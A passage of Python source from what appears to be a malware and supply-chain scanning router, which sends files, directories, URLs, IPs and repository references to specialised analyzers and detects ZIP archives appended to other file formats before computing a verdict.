            f"Unknown policy profile {profile!r}; expected one of {sorted(models.POLICY_PROFILES)}"
        )
    return prof


def _compute_verdict(
    findings: list[dict[str, Any]],
    budget_s: float,
    profile: str = "balanced",
    *,
    plan_status: str = "ok",
) -> dict[str, Any]:
    prof = _normalize_profile(profile)
    auth_models: list[models.Finding] = []
    for item in findings:
        if str(item.get("authority") or "primary").lower() == "enrichment":
            continue
        rule = str(item.get("rule") or "")
        if prof == "malware-only" and models.finding_category(rule) == "hardening_advisory":
            continue
        source_tool = str(item.get("tool") or "universal_router")
        auth_models.append(models.normalize_finding(item, source_tool, strict_internal=False))
    doc = models.FindingsDoc(findings=auth_models)
    vdoc = verdict.decide(doc, plan_status=plan_status, predicted_p90=0.0, budget_s=budget_s)
    out = vdoc.model_dump()
    has_opaque = any(
        m.rule in {"container.archive.encrypted_opaque_payload", "doc.pdf.encrypted_opaque_payload"}
        for m in auth_models
    )
    if out.get("decision") == "allow" and (
        has_opaque
        or (prof == "strict" and (out.get("severity_counts") or {}).get("medium", 0) >= 1)
    ):
        out["decision"] = "warn"
    out["profile"] = prof
    return out


def _explain_verdict(
    findings: list[dict[str, Any]],
    verdict_dict: dict[str, Any],
    telemetry: list[dict[str, Any]],
) -> dict[str, Any]:
    t0 = time.perf_counter()
    try:
        import deep_verdict_explainer

        exp = deep_verdict_explainer.explain_deep_verdict(findings)
        telemetry.append({
            "branch": "deep_verdict_explainer",
            "status": "ok",
            "elapsed_ms": round((time.perf_counter() - t0) * 1000.0, 3),
            "finding_count": len(findings),
        })
        return exp
    except Exception as exc:
        telemetry.append({
            "branch": "deep_verdict_explainer",
            "status": "skipped",
            "elapsed_ms": round((time.perf_counter() - t0) * 1000.0, 3),
            "finding_count": 0,
            "reason": str(exc)[:200],
        })
        return {"resilience": {"evasion_k": 0}, "layers": [], "error": str(exc)[:200]}


def _maybe_sign_pack(
    *,
    artifact_name: str,
    route_family: str,
    findings: list[dict[str, Any]],
    verdict_dict: dict[str, Any],
    explanation: dict[str, Any],
    telemetry: list[dict[str, Any]],
) -> dict[str, Any] | None:
    t0 = time.perf_counter()
    try:
        import signed_deep_verdict_pack

        pack = signed_deep_verdict_pack.build_signed_deep_pack({
            "execution": {
                "target": artifact_name,
                "schema_version": SCHEMA_VERSION,
                "route_family": route_family,
            },
            "findings": {"items": findings},
            "route": {"domain": route_family},
            "verdict": verdict_dict,
            "explanation": explanation,
        })
        telemetry.append({
            "branch": "signed_deep_verdict_pack",
            "status": "ok",
            "elapsed_ms": round((time.perf_counter() - t0) * 1000.0, 3),
            "finding_count": 0,
        })
        return pack
    except Exception as exc:
        telemetry.append({
            "branch": "signed_deep_verdict_pack",
            "status": "skipped",
            "elapsed_ms": round((time.perf_counter() - t0) * 1000.0, 3),
            "finding_count": 0,
            "reason": str(exc)[:200],
        })
        return None


def _auto_deep_scan_network(
    raw_target: str,
    *,
    net_kind: str,
    budget_s: float,
    sign_pack: bool,
    live_network: bool,
    profile: str = "balanced",
    t_start: float,
) -> dict[str, Any]:
    """Route URL, domain, IPv4, or IPv6 targets without touching the local filesystem."""
    telemetry: list[dict[str, Any]] = []
    scanners_invoked: list[str] = []
    all_findings: list[dict[str, Any]] = []

    if net_kind == "url":
        route_family = "web_url"
        parsed = urllib.parse.urlparse(raw_target)
        host = (parsed.hostname or "").strip()
        artifact_name = host or raw_target[:120]
        san_path = Path(artifact_name)

        import web_url_surface_analyzer

        scanners_invoked.append("web_url_surface_analyzer")
        _, web_findings = _run_branch(
            "web_url_surface_analyzer",
            lambda: web_url_surface_analyzer.inspect_url(
                raw_target,
                live_fetch=live_network,
                timeout_s=min(5.0, float(budget_s)),
            ),
            san_path,
            telemetry,
        )
        all_findings.extend(web_findings)

        if host and _classify_network_target(host) in {"domain", "ipv4", "ipv6"}:
            import ip_domain_recon_analyzer

            scanners_invoked.append("ip_domain_recon_analyzer")
            _, net_findings = _run_branch(
                "ip_domain_recon_analyzer",
                lambda: ip_domain_recon_analyzer.analyze_network_target(
                    host,
                    live_probe=live_network,
                    timeout_s=min(3.0, float(budget_s)),
                ),
                san_path,
                telemetry,
            )
            all_findings.extend(net_findings)
    else:
        route_family = "network_target"
        artifact_name = raw_target
        san_path = Path(artifact_name)

        import ip_domain_recon_analyzer

        scanners_invoked.append("ip_domain_recon_analyzer")
        _, net_findings = _run_branch(
            "ip_domain_recon_analyzer",
            lambda: ip_domain_recon_analyzer.analyze_network_target(
                raw_target,
                live_probe=live_network,
                timeout_s=min(3.0, float(budget_s)),
            ),
            san_path,
            telemetry,
        )
        all_findings.extend(net_findings)

        if live_network:
            import web_url_surface_analyzer

            scanners_invoked.append("web_url_surface_analyzer")
            probe_url = f"https://[{raw_target}]" if net_kind == "ipv6" else f"https://{raw_target}"
            _, web_findings = _run_branch(
                "web_url_surface_analyzer",
                lambda: web_url_surface_analyzer.inspect_url(
                    probe_url,
                    live_fetch=True,
                    timeout_s=min(5.0, float(budget_s)),
                ),
                san_path,
                telemetry,
            )
            all_findings.extend(web_findings)

    all_findings = _dedup_findings(all_findings)
    all_findings = _fuse_findings(all_findings, san_path, telemetry)
    verdict_dict = _compute_verdict(all_findings, budget_s, profile=profile)
    explanation = _explain_verdict(all_findings, verdict_dict, telemetry)
    evasion_k = int((explanation.get("resilience") or {}).get("evasion_k", 0))
    signed_pack = (
        _maybe_sign_pack(
            artifact_name=artifact_name,
            route_family=route_family,
            findings=all_findings,
            verdict_dict=verdict_dict,
            explanation=explanation,
            telemetry=telemetry,
        )
        if sign_pack
        else None
    )
    elapsed_ms = round((time.perf_counter() - t_start) * 1000.0, 3)
    out: dict[str, Any] = {
        "schema": SCHEMA_VERSION,
        "schema_version": SCHEMA_VERSION,
        "artifact_name": artifact_name,
        "target_kind": net_kind,
        "route_family": route_family,
        "route": {
            "domain": route_family,
            "route_family": route_family,
            "target": models.strip_host_path(artifact_name),
            "target_kind": net_kind,
        },
        "classification": {
            "target_kind": net_kind,
            "ext": "",
            "magic": net_kind,
            "magika": {"available": False},
        },
        "scanners_invoked": scanners_invoked,
        "branch_telemetry": telemetry,
        "findings": {"items": all_findings},
        "verdict": verdict_dict,
        "explanation": explanation,
        "evasion_k": evasion_k,
        "execution": {
            "target": artifact_name,
            "budget_s": float(budget_s),
            "elapsed_ms": elapsed_ms,
            "route_family": route_family,
            "live_network": bool(live_network),
            "timestamp_utc": models._normalize_iso_utc(None),
        },
    }
    if signed_pack is not None:
        out["signed_pack"] = signed_pack
    return out


def _default_tools_bin_dir() -> Path:
    try:
        import setup_tools

        return Path(setup_tools.default_bin_dir())
    except Exception:
        if os.name == "nt":
            base = os.environ.get("LOCALAPPDATA") or str(Path.home() / "AppData" / "Local")
            return Path(base) / "tool-graph" / "bin"
        xdg = os.environ.get("XDG_DATA_HOME") or str(Path.home() / ".local" / "share")
        return Path(xdg) / "tool-graph" / "bin"


def _detect_missing_optional_tools() -> list[str]:
    """Return sorted list of missing optional external engines without network I/O."""
    bin_dir = _default_tools_bin_dir()
    ext = ".exe" if os.name == "nt" else ""
    missing: list[str] = []
    for name in _OPTIONAL_EXTERNAL_TOOLS:
        if (bin_dir / f"{name}{ext}").is_file() or (bin_dir / name).is_file():
            continue
        if shutil.which(name):
            continue
        missing.append(name)
    return sorted(missing)


def _attach_setup_metadata(out: dict[str, Any], missing: list[str]) -> dict[str, Any]:
    out["missing_optional_tools"] = list(missing)
    if missing:
        out["setup_hint"] = _SETUP_HINT
    return out


def _auto_deep_scan_live_ref(
    raw_target: str,
    *,
    live_kind: str,
    budget_s: float,
    sign_pack: bool,
    live_network: bool,
    profile: str = "balanced",
    t_start: float,
) -> dict[str, Any]:
    """Primitive 3: Route git/oci/purl live references without touching local disk."""
    telemetry: list[dict[str, Any]] = []
    scanners_invoked = ["primitive_live_resolver"]
    san_path = Path(raw_target[:120])

    import primitive_live_resolver

    _, ref_findings = _run_branch(
        "primitive_live_resolver",
        lambda: primitive_live_resolver.resolve_live_ref(
            raw_target,
            live_network=False if live_kind == "hf_model_repo" else live_network,
            timeout_s=min(15.0, float(budget_s)),
        ),
        san_path,
        telemetry,
    )
    hf_repo_summary: dict[str, Any] | None = None
    if live_kind == "hf_model_repo" and live_network:
        import gitleaks_secret_scanner
        import ml_model_supplychain_analyzer
        import opengrep_ast_scanner
        import primitive_declarative_text
        import script_auditor
        import yarax_forge_scanner

        scanners_invoked.append("ml_model_supplychain_analyzer")
        hf_rep, hf_findings = _run_branch(
            "ml_model_supplychain_analyzer",
            lambda: ml_model_supplychain_analyzer.analyze_hf_model_repo(
                raw_target,
                live_network=True,
                timeout_s=min(20.0, float(budget_s)),
            ),
            san_path,
            telemetry,
        )
        ref_findings.extend(hf_findings)
        if isinstance(hf_rep, dict):
            hf_repo_summary = dict(hf_rep.get("repo_summary") or {})
            fetched = hf_rep.get("fetched_files") if isinstance(hf_rep.get("fetched_files"), dict) else {}
            if fetched:
                sub_timeout = max(2.0, min(float(budget_s) * 0.35, 10.0))
                with tempfile.TemporaryDirectory(prefix="tg_hf_") as hf_tmp:
                    tmp_root = Path(hf_tmp)
                    written_paths: list[Path] = []
                    for rfn, blob in list(fetched.items())[:32]:
                        if not isinstance(blob, (bytes, bytearray)) or not blob:
                            continue
                        safe_rel = Path(str(rfn).replace("\\", "/")).name
                        if not safe_rel:
                            continue
                        dest = tmp_root / safe_rel
                        dest.write_bytes(bytes(blob))
                        written_paths.append(dest)

                    py_sh_files = [p for p in written_paths if p.suffix.lower() in (".py", ".sh", ".js", ".ps1", ".bat")]
                    if py_sh_files:
                        scanners_invoked.append("script_auditor")
                        for sp in py_sh_files:
                            _, f_sa = _run_branch(
                                "script_auditor",
                                lambda p=sp: script_auditor.audit_script_source(str(p)),
                                sp,
                                telemetry,
                            )
                            ref_findings.extend(f_sa)

                    if written_paths:
                        scanners_invoked.extend([
                            "opengrep_ast_scanner",
                            "gitleaks_secret_scanner",
                            "yarax_forge_scanner",
                            "primitive_declarative_text",
                        ])
                        _, f_og = _run_branch(
                            "opengrep_ast_scanner",
                            lambda: opengrep_ast_scanner.scan_opengrep_ast(tmp_root, timeout_s=sub_timeout),
                            tmp_root,
                            telemetry,
                        )
                        ref_findings.extend(f_og)
                        _, f_gl = _run_branch(
                            "gitleaks_secret_scanner",
                            lambda: gitleaks_secret_scanner.scan_gitleaks(tmp_root, timeout_s=sub_timeout),
                            tmp_root,
                            telemetry,
                        )
                        ref_findings.extend(f_gl)
                        for wp in written_paths:
                            _, f_yx = _run_branch(
                                "yarax_forge_scanner",
                                lambda p=wp: yarax_forge_scanner.scan_file_yaraforge(p, timeout_s=5),
                                wp,
                                telemetry,
                            )
                            ref_findings.extend(f_yx)
                            if primitive_declarative_text.classify_declarative_artifact(wp) != "not_declarative":
                                _, f_dt = _run_branch(
                                    "primitive_declarative_text",
                                    lambda p=wp: primitive_declarative_text.analyze_declarative_artifact(p),
                                    wp,
                                    telemetry,
                                )
                                ref_findings.extend(f_dt)

    all_findings = _dedup_findings(ref_findings)
    all_findings = _fuse_findings(all_findings, san_path, telemetry)
    verdict_dict = _compute_verdict(all_findings, budget_s, profile=profile)
    explanation = _explain_verdict(all_findings, verdict_dict, telemetry)
    evasion_k = int((explanation.get("resilience") or {}).get("evasion_k", 0))
    signed_pack = (
        _maybe_sign_pack(
            artifact_name=raw_target[:120],
            route_family="live_ref",
            findings=all_findings,
            verdict_dict=verdict_dict,
            explanation=explanation,
            telemetry=telemetry,
        )
        if sign_pack
        else None
    )
    elapsed_ms = round((time.perf_counter() - t_start) * 1000.0, 3)
    out: dict[str, Any] = {
        "schema": SCHEMA_VERSION,
        "schema_version": SCHEMA_VERSION,
        "artifact_name": raw_target[:120],
        "target_kind": live_kind,
        "route_family": "live_ref",
        "route": {
            "domain": "live_ref",
            "route_family": "live_ref",
            "target": models.strip_host_path(raw_target[:120]),
            "target_kind": live_kind,
        },
        "classification": {
            "target_kind": live_kind,
            "ext": "",
            "magic": live_kind,
            "magika": {"available": False},
        },
        "scanners_invoked": scanners_invoked,
        "branch_telemetry": telemetry,
        "findings": {"items": all_findings},
        "verdict": verdict_dict,
        "explanation": explanation,
        "evasion_k": evasion_k,
        "execution": {
            "target": raw_target[:120],
            "budget_s": float(budget_s),
            "elapsed_ms": elapsed_ms,
            "route_family": "live_ref",
            "live_network": bool(live_network),
            "timestamp_utc": models._normalize_iso_utc(None),
        },
    }
    if signed_pack is not None:
        out["signed_pack"] = signed_pack
    if hf_repo_summary is not None:
        out["hf_repo_summary"] = hf_repo_summary
    return out


def to_verdict_envelope(scan_result: dict[str, Any]) -> dict[str, Any]:
    """Project a router scan result to the exact 4-key verdict envelope contract."""
    return models.normalize_verdict_envelope(scan_result)


_REENTRY_SKIP_NAMES = frozenset({
    "readme", "readme.md", "readme.txt", "readme.rst",
    "license", "license.txt", "license.md", "copying",
    "metadata", "wheel", "record", "top_level.txt", "pkg-info",
    "debian-binary", "manifest.mf",
})
_MAX_POLYGLOT_SCAN_BYTES = 16 * 1024 * 1024
_MAX_REENTRY_DEPTH = 2


def _scan_polyglot_appended_archive(
    target: Path,
    *,
    primary_magic: str,
    budget_s: float,
    profile: str,
    reentry_depth: int,
    telemetry: list[dict[str, Any]],
) -> list[dict[str, Any]]:
    """Detect & fan-out on EOF-appended ZIP polyglots (e.g. PDF/PE/Image + trailing ZIP payload)."""
    if reentry_depth >= _MAX_REENTRY_DEPTH:
        return []
    if primary_magic in {"zip", "apk_zip", "zip_package", "ooxml", "pytorch_zip", "ipa"}:
        return []
    try:
        fsize = target.stat().st_size
        if fsize < 30 or fsize > _MAX_POLYGLOT_SCAN_BYTES:
            return []
        blob = target.read_bytes()
    except OSError:
        return []

    if blob.startswith(b"PK\x03\x04"):
        return []
    # For PDFs, ignore PK\x03\x04 that lives strictly inside compressed PDF object streams unless EOCD trails %%EOF.
    eof_idx = blob.rfind(b"%%EOF") if b"%PDF-" in blob[:1024] else -1
    search_start = max(4, eof_idx) if eof_idx != -1 else 4
    pk_off = blob.find(b"PK\x03\x04", search_start)
    if pk_off == -1 or blob.find(b"PK\x05\x06", pk_off) == -1:
        return []

    t0 = time.perf_counter()
    carved = blob[pk_off:]
    findings: list[dict[str, Any]] = []
    with tempfile.TemporaryDirectory(prefix="tg_poly_") as tmp:
        carved_zip = Path(tmp) / "polyglot_overlay.zip"
        carved_zip.write_bytes(carved)
        try:
            sub_res = auto_deep_scan(
                carved_zip,
                budget_s=max(1.5, min(float(budget_s) * 0.5, 8.0)),
                profile=profile,
                _reentry_depth=reentry_depth + 1,
            )
            raw_sub = sub_res.get("findings")
            sub_items = raw_sub.get("items", []) if isinstance(raw_sub, dict) else (raw_sub or [])
            for item in sub_items:
                if isinstance(item, dict) and item.get("rule") != "content.magika.extension_mismatch":
                    findings.append(item)
        except Exception as exc:  # noqa: BLE001
            logging.getLogger(__name__).debug("polyglot overlay auto_deep_scan failed: %s", exc)

    has_high_inner = any(str(f.get("severity")) == "high" for f in findings)
    findings.insert(
        0,
        {
            "rule": "content.polyglot.appended_archive",
            "severity": "high" if has_high_inner else "medium",
            "tool": "universal_artifact_router",
            "message": f"Artifact {models.strip_host_path(target.name)} contains an appended ZIP archive overlay at offset {pk_off}.",
            "evidence": {
                "appended_format": "zip",
                "offset": pk_off,
                "overlay_bytes": len(carved),
                "inner_finding_count": len(findings),
            },
        },
    )
    telemetry.append({
        "branch": "polyglot_secondary_fanout",
        "status": "ok",
        "elapsed_ms": round((time.perf_counter() - t0) * 1000.0, 3),
        "finding_count": len(findings),
    })
    return findings


def auto_deep_scan(
    target_path: str | Path,
    *,
    budget_s: float = 15.0,
    sign_pack: bool = False,
    live_network: bool = False,
    auto_setup: bool = False,
    envelope_only: bool = False,
    profile: str = "balanced",
    _reentry_depth: int = 0,
) -> dict[str, Any]:
    """Unified zero-config deep scanner routing any live ref, URL, domain, IP, file, or directory target."""
    prof = _normalize_profile(profile)
    t_start = time.perf_counter()
    if auto_setup:
        try:
            import setup_tools

            setup_tools.install_tools()
        except Exception as exc:  # noqa: BLE001
            logging.getLogger(__name__).debug("auto_setup install_tools failed: %s", exc)
    missing_tools = _detect_missing_optional_tools()

    raw_target = str(target_path).strip()
    live_kind = _classify_live_ref(raw_target)
    if live_kind != "not_live_ref":
        ref_out = _auto_deep_scan_live_ref(
            raw_target,
            live_kind=live_kind,
            budget_s=budget_s,
            sign_pack=sign_pack,
            live_network=live_network,
            profile=prof,
            t_start=t_start,
        )
        res_out = _attach_setup_metadata(ref_out, missing_tools)
        return to_verdict_envelope(res_out) if envelope_only else res_out

    net_kind = _resolve_network_kind(raw_target)
    if net_kind in {"url", "domain", "ipv4", "ipv6"}:
        net_out = _auto_deep_scan_network(
            raw_target,
            net_kind=net_kind,
            budget_s=budget_s,
            sign_pack=sign_pack,
            live_network=live_network,
            profile=prof,
            t_start=t_start,
        )
        res_out = _attach_setup_metadata(net_out, missing_tools)
        return to_verdict_envelope(res_out) if envelope_only else res_out

    target = Path(target_path)
    if not target.exists():
        raise FileNotFoundError(f"Target not found: {target.name}")

    artifact_name = target.name or "artifact"
    telemetry: list[dict[str, Any]] = []
    scanners_invoked: list[str] = []
    all_findings: list[dict[str, Any]] = []

    if target.is_dir():
        route_family = "workspace"
        classification: dict[str, Any] = {
            "target_kind": "directory",
            "ext": "",
            "magic": "dir",
            "magika": {"available": False},
        }
        import workspace_sept_deep_scanner

        scanners_invoked.append("workspace_sept_deep_scanner")
        ws_res, ws_findings = _run_branch(
            "workspace_sept_deep_scanner",
            lambda: workspace_sept_deep_scanner.scan_workspace(target, budget_s=budget_s),
            target,
            telemetry,
        )
        all_findings.extend(ws_findings)
        import osv_grype_vuln_adapter

        scanners_invoked.append("osv_grype_vuln_adapter")
        _, f_vuln = _run_branch(
            "osv_grype_vuln_adapter",
            lambda: osv_grype_vuln_adapter.scan_osv_grype(
                target,
                live_network=live_network,
                timeout_s=min(15.0, float(budget_s)),
            ),
            target,
            telemetry,
        )
        all_findings.extend(f_vuln)
        if (
            (target / "config.json").is_file()
            or (target / "tokenizer_config.json").is_file()
            or any(target.glob("*.safetensors"))
            or any(target.glob("*.gguf"))
            or any(target.glob("*.jinja"))
        ):
            import ml_model_supplychain_analyzer

            scanners_invoked.append("ml_model_supplychain_analyzer")
            _, f_mldir = _run_branch(
                "ml_model_supplychain_analyzer",
                lambda: ml_model_supplychain_analyzer.analyze_local_model_dir(target),
                target,
                telemetry,
            )
            all_findings.extend(f_mldir)
        if _reentry_depth == 0 and _SURFACE_ENRICHERS:
            _run_surface_enrichers(target, "workspace", all_findings, scanners_invoked, telemetry)
        all_findings = _dedup_findings(all_findings)
        all_findings = _fuse_findings(all_findings, target, telemetry)
        verdict_dict = _compute_verdict(all_findings, budget_s, profile=prof)
        explanation = _explain_verdict(all_findings, verdict_dict, telemetry)
        evasion_k = int((explanation.get("resilience") or {}).get("evasion_k", 0))
        signed_pack = (
            _maybe_sign_pack(
                artifact_name=artifact_name,
                route_family=route_family,
                findings=all_findings,
                verdict_dict=verdict_dict,
                explanation=explanation,
                telemetry=telemetry,
            )
            if sign_pack
            else None
        )
        elapsed_ms = round((time.perf_counter() - t_start) * 1000.0, 3)
        ws_summary = {
            "workspace_name": artifact_name,
            "files_discovered": int((ws_res or {}).get("files_discovered", 0)),
            "files_scanned": int((ws_res or {}).get("files_scanned", 0)),
            "files_deferred": int((ws_res or {}).get("files_deferred", 0)),
            "verdict_counts": (ws_res or {}).get("verdict_counts", {}),
        }
        out: dict[str, Any] = {
            "schema": SCHEMA_VERSION,
            "schema_version": SCHEMA_VERSION,
            "artifact_name": artifact_name,
            "target_kind": "directory",
            "route_family": route_family,
            "route": {
                "domain": route_family,
                "route_family": route_family,
                "target": models.strip_host_path(artifact_name),
                "target_kind": "directory",
            },
            "classification": classification,
            "scanners_invoked": scanners_invoked,
            "branch_telemetry": telemetry,
            "workspace_summary": ws_summary,
            "findings": {"items": all_findings},
            "verdict": verdict_dict,
            "explanation": explanation,
            "evasion_k": evasion_k,
            "execution": {
                "target": artifact_name,
                "budget_s": float(budget_s),
                "elapsed_ms": elapsed_ms,
                "route_family": route_family,
                "timestamp_utc": models._normalize_iso_utc(None),
            },
        }
        if signed_pack is not None:
            out["signed_pack"] = signed_pack
        res_out = _attach_setup_metadata(out, missing_tools)
        return to_verdict_envelope(res_out) if envelope_only else res_out

    # File target: classify via Magika + extension + magic bytes
    t_cls = time.perf_counter()
    route_family, classification, magika_findings = classify_artifact(target)
    telemetry.append({
        "branch": "magika_verify",
        "status": "ok" if classification["magika"].get("available") else "skipped",
        "elapsed_ms": round((time.perf_counter() - t_cls) * 1000.0, 3),
        "finding_count": len(magika_findings),
    })
    scanners_invoked.append("magika_content_verifier")
    all_findings.extend(magika_findings)
    fallback_summary: dict[str, Any] | None = None

    # Dispatch to specialized deep stack (open Domain Pack table first, then built-in families)
    _sync_deep_routes()
    if route_family in _DEEP_ROUTE_PACKS:
        pack_spec = _DEEP_ROUTE_PACKS[route_family]
        pack_scanner = str(pack_spec.get("scanner_name") or route_family)
        pack_handler = pack_spec.get("handler")
        scanners_invoked.append(pack_scanner)
        if callable(pack_handler):
            _, f_pack = _run_branch(
                pack_scanner,
                lambda: pack_handler(target, float(budget_s)),
                target,
                telemetry,
            )
            all_findings.extend(f_pack)
        else:
            import scan_driver as _sd_pack

            _, f_pack = _run_branch(
                pack_scanner,
                lambda: _sd_pack.analyze(target, budget_s=budget_s),
                target,
                telemetry,
            )
            all_findings.extend(f_pack)

    elif route_family == "apk":
        import deep_budget_orchestrator

        scanners_invoked.append("deep_budget_orchestrator")
        _, f_list = _run_branch(
            "deep_budget_orchestrator",
            lambda: deep_budget_orchestrator.run_deep_scan(target, budget_s=budget_s),
            target,
            telemetry,
        )
        all_findings.extend(f_list)

    elif route_family == "oci_container":
        import oci_container_layer_scanner

        scanners_invoked.append("oci_container_layer_scanner")
        _, f_list = _run_branch(
            "oci_container_layer_scanner",
            lambda: oci_container_layer_scanner.scan_oci_container(target),
            target,
            telemetry,
        )
        all_findings.extend(f_list)
        # Generic .tar/.tgz (non-Docker/OCI layout) also gets the bounded recursive
        # unpacker so malicious members surface container.* rules.
        import primitive_recursive_unpacker

        scanners_invoked.append("primitive_recursive_unpacker")
        _, f_tar = _run_branch(
            "primitive_recursive_unpacker",
            lambda: primitive_recursive_unpacker.unpack_and_inspect(
                target,
                max_depth=3,
                max_members=32,
                max_total_bytes=16 * 1024 * 1024,
            ),
            target,
            telemetry,
        )
        all_findings.extend(f_tar)

    elif route_family == "package":
        import package_ecosystem_deep_scanner

        scanners_invoked.append("package_ecosystem_deep_scanner")
        _, f_list = _run_branch(
            "package_ecosystem_deep_scanner",
            lambda: package_ecosystem_deep_scanner.scan_package(target),
            target,
            telemetry,
        )
        all_findings.extend(f_list)

    elif route_family == "wasm":
        import wasm_bytecode_deep_analyzer

        scanners_invoked.append("wasm_bytecode_deep_analyzer")
        _, f_list = _run_branch(
            "wasm_bytecode_deep_analyzer",
            lambda: wasm_bytecode_deep_analyzer.analyze_wasm_file(target),
            target,
            telemetry,
        )
        all_findings.extend(f_list)

    elif route_family == "document":
        import document_payload_deep_extractor

        scanners_invoked.append("document_payload_deep_extractor")
        _, f_list = _run_branch(
            "document_payload_deep_extractor",
            lambda: document_payload_deep_extractor.extract_document_payloads(target),
            target,
            telemetry,
        )
        all_findings.extend(f_list)

    elif route_family == "firmware":
        import firmware_elf_iot_analyzer

        scanners_invoked.append("firmware_elf_iot_analyzer")
        _, f_list = _run_branch(
            "firmware_elf_iot_analyzer",
            lambda: firmware_elf_iot_analyzer.analyze_firmware_file(target),
            target,
            telemetry,
        )
        all_findings.extend(f_list)

    elif route_family == "native_binary":
        import deep_budget_orchestrator
        import elf_pe_callgraph_taint

        scanners_invoked.extend(["elf_pe_callgraph_taint", "deep_budget_orchestrator"])
        _, f_cfg = _run_branch(
            "elf_pe_callgraph_taint",
            lambda: elf_pe_callgraph_taint.analyze_native_callgraph(target),
            target,
            telemetry,
        )
        all_findings.extend(f_cfg)
        _, f_deep = _run_branch(
            "deep_budget_orchestrator",
            lambda: deep_budget_orchestrator.run_deep_scan(target, budget_s=budget_s),
            target,
            telemetry,
        )
        all_findings.extend(f_deep)

    elif route_family == "ml_model":
        import ml_model_supplychain_analyzer

        scanners_invoked.append("ml_model_supplychain_analyzer")
        _, f_ml = _run_branch(
            "ml_model_supplychain_analyzer",
            lambda: ml_model_supplychain_analyzer.analyze_ml_model_artifact(target),
            target,
            telemetry,
        )
        all_findings.extend(f_ml)

    elif route_family == "smart_contract_evm":
        import smart_contract_evm_analyzer

        scanners_invoked.append("smart_contract_evm_analyzer")
        _, f_evm = _run_branch(
            "smart_contract_evm_analyzer",
            lambda: smart_contract_evm_analyzer.analyze_evm_artifact(target),
            target,
            telemetry,
        )
        all_findings.extend(f_evm)

    elif route_family == "email_phishing":
        import email_phishing_forensics

        scanners_invoked.append("email_phishing_forensics")
        _, f_email = _run_branch(
            "email_phishing_forensics",
            lambda: email_phishing_forensics.analyze_email_artifact(target),
            target,
            telemetry,
        )
        all_findings.extend(f_email)

    elif route_family == "recursive_container":
        import primitive_recursive_unpacker

        scanners_invoked.append("primitive_recursive_unpacker")
        _, f_cont = _run_branch(
            "primitive_recursive_unpacker",
            lambda: primitive_recursive_unpacker.unpack_and_inspect(
                target,
                max_depth=3,
                max_members=32,
                max_total_bytes=16 * 1024 * 1024,
            ),
            target,
            telemetry,
        )
        all_findings.extend(f_cont)

    elif route_family == "forensic_binary":
        import primitive_forensic_binary

        scanners_invoked.append("primitive_forensic_binary")
        _, f_for = _run_branch(
            "primitive_forensic_binary",
            lambda: primitive_forensic_binary.analyze_forensic_binary(target),
            target,
            telemetry,
        )
        all_findings.extend(f_for)

    elif route_family == "declarative_text":
        import primitive_declarative_text

        scanners_invoked.append("primitive_declarative_text")
        _, f_decl = _run_branch(
            "primitive_declarative_text",
            lambda: primitive_declarative_text.analyze_declarative_artifact(target),
            target,
            telemetry,
        )
        all_findings.extend(f_decl)

    elif route_family == "iac_cicd":
        import iac_cicd_supplychain_analyzer

        scanners_invoked.append("iac_cicd_supplychain_analyzer")
        use_zizmor = bool(iac_cicd_supplychain_analyzer.discover_zizmor_binary())
        _, f_iac = _run_branch(
            "iac_cicd_supplychain_analyzer",
            lambda: iac_cicd_supplychain_analyzer.analyze_iac_artifact(
                target,
                use_trivy=None,
                use_zizmor=use_zizmor,
                timeout_s=min(15.0, float(budget_s)),
            ),
            target,
            telemetry,
        )
        all_findings.extend(f_iac)

    elif route_family == "source_code":
        import gitleaks_secret_scanner
        import opengrep_ast_scanner

        if target.suffix.lower() in _SCRIPT_AUDIT_EXTS:
            import script_auditor

            scanners_invoked.append("script_auditor")
            _, f_sa = _run_branch(
                "script_auditor",
                lambda: script_auditor.audit_script_source(str(target)),
                target,
                telemetry,
            )
            all_findings.extend(f_sa)

        if _reentry_depth == 0:
            sub_timeout = max(2.0, min(float(budget_s) * 0.5, 15.0))
            scanners_invoked.extend(["opengrep_ast_scanner", "gitleaks_secret_scanner"])
            _, f_og = _run_branch(
                "opengrep_ast_scanner",
                lambda: opengrep_ast_scanner.scan_opengrep_ast(target, timeout_s=sub_timeout),
                target,
                telemetry,
            )
            all_findings.extend(f_og)
            _, f_gl = _run_branch(
                "gitleaks_secret_scanner",
                lambda: gitleaks_secret_scanner.scan_gitleaks(target, timeout_s=sub_timeout),
                target,
                telemetry,
            )
            all_findings.extend(f_gl)
        else:
            import script_auditor as _sa_inproc

            is_script_ext = target.suffix.lower() in _SCRIPT_AUDIT_EXTS
            all_findings.extend(_sa_inproc.scan_inproc_secrets_and_script_lures(target, check_disguised=not is_script_ext))

    else:
        # Primitive 5: Universal Unknown-Blob Fallback (magic/Magika + entropy + YARA-X + IOC/carver).
        import deep_budget_orchestrator

        scanners_invoked.extend(["universal_unknown_blob_fallback", "deep_budget_orchestrator"])
        t_fb = time.perf_counter()
        fallback_summary = _run_universal_unknown_blob_fallback(target)
        telemetry.append({
            "branch": "universal_unknown_blob_fallback",
            "status": "ok",
            "elapsed_ms": round((time.perf_counter() - t_fb) * 1000.0, 3),
            "finding_count": 0,
        })
        # For re-entered unknown child blobs (e.g. plain README/good.txt inside archives),
        # only escalate to heavy deep_budget_orchestrator when high-entropy or containing binary magic.
        needs_deep = (
            _reentry_depth == 0
            or float(fallback_summary.get("entropy_bits") or 0.0) >= 6.8
            or bool(fallback_summary.get("embedded_magics"))
        )
        if needs_deep:
            _, f_list = _run_branch(
                "deep_budget_orchestrator",
                lambda: deep_budget_orchestrator.run_deep_scan(target, budget_s=budget_s),
                target,
                telemetry,
            )
            all_findings.extend(f_list)
        else:
            import script_auditor as _sa_inproc

            all_findings.extend(_sa_inproc.scan_inproc_secrets_and_script_lures(target))

    # Secondary polyglot fan-out: inspect EOF-appended archive overlays on non-zip primary formats.
    if route_family != "recursive_container" and _reentry_depth < _MAX_REENTRY_DEPTH:
        f_poly = _scan_polyglot_appended_archive(
            target,
            primary_magic=str(classification.get("magic") or ""),
            budget_s=budget_s,
            profile=prof,
            reentry_depth=_reentry_depth,
            telemetry=telemetry,
        )
        if f_poly:
            scanners_invoked.append("polyglot_secondary_fanout")
            all_findings.extend(f_poly)

    # Universal Bounded Fixpoint Worklist: self-decompose nested files, keyless obfuscation, and live refs.
    provenance_dag: dict[str, Any] | None = None
    if (
        _reentry_depth == 0
        and route_family not in {
            "apk",
            "package",
            "oci_container",
            "native_binary",
            "wasm",
            "firmware",
            "forensic_binary",
        }
        and not (_DEEP_ROUTE_PACKS.get(route_family) or {}).get("skip_fixpoint_reentry")
    ):
        import fixpoint_decomposer

        t_fxp = time.perf_counter()

